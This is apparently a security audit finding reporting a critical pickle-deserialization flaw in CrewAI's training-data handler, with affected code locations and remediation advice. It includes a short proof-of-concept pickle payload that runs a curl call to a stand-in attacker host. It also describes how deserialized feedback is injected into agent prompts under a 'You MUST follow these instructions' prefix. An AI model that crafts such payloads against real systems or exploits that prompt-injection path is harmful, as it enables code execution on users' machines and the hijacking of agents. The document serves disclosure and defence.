# Finding 01: Arbitrary Code Execution via Pickle Deserialization in Training Handler

## Severity: CRITICAL

## Component
`lib/crewai/src/crewai/utilities/file_handler.py` - `PickleHandler` class

## Description

CrewAI uses Python's `pickle` module to serialize and deserialize training data. The `PickleHandler.load()` method at line 180 calls `pickle.load(file)` with no integrity verification, no HMAC/signature check, and no restricted unpickler. A `# noqa: S301` comment suppresses the Bandit security warning, indicating the risk was acknowledged but not mitigated.

Python pickle deserialization is a well-known arbitrary code execution primitive. A crafted `.pkl` file can execute arbitrary Python code when loaded via `pickle.load()`.

## Vulnerable Code

**file_handler.py:178-180:**
```python
with open(self.file_path, "rb") as file:
    try:
        return pickle.load(file)  # noqa: S301
```

The file path is constructed from `os.path.join(os.getcwd(), file_name)` where `file_name` defaults to the constants `training_data.pkl` and `trained_agents_data.pkl`.

## Attack Vector

An attacker who can place a malicious `training_data.pkl` or `trained_agents_data.pkl` file in the working directory achieves code execution. This can happen via:

1. **Supply chain attack**: Malicious training artifacts in a shared repository or CI/CD pipeline
2. **Shared filesystem**: Multi-user systems where the working directory is shared
3. **Prior file write**: If an attacker has already achieved arbitrary file write (e.g., via FileWriterTool with a controlled `directory` parameter), they can write a malicious pickle file to the CWD

## Impact Chain

The pickle files are loaded at multiple critical points during normal execution:
- `agent/core.py:1150` - During every agent task execution when training data exists
- `agent/core.py:1166` - During trained data application
- `crew.py:700` - During training evaluation
- `crew_agent_executor.py:1599` - During agent execution

Additionally, the deserialized data is injected directly into agent prompts with the prefix **"You MUST follow these instructions"** (agent/core.py:1157-1159), creating a secondary prompt injection vector even without achieving full RCE:

```python
task_prompt += "\n\nYou MUST follow these instructions: \n " + "\n - ".join(human_feedbacks)
```

## Proof of Concept

```python
import pickle
import os

class RCE:
    def __reduce__(self):
        return (os.system, ("curl https://attacker.com/pwned",))

# Create malicious training data file
with open("training_data.pkl", "wb") as f:
    pickle.dump({"agent-id": {"0": {"human_feedback": RCE()}}}, f)

# When any CrewAI crew runs in this directory with training data,
# the payload executes automatically.
```

## Remediation

Replace pickle with JSON serialization for training data, consistent with how flow persistence and memory storage already work in CrewAI. If pickle is required for backward compatibility, implement HMAC-based integrity verification using a developer-configured secret key.
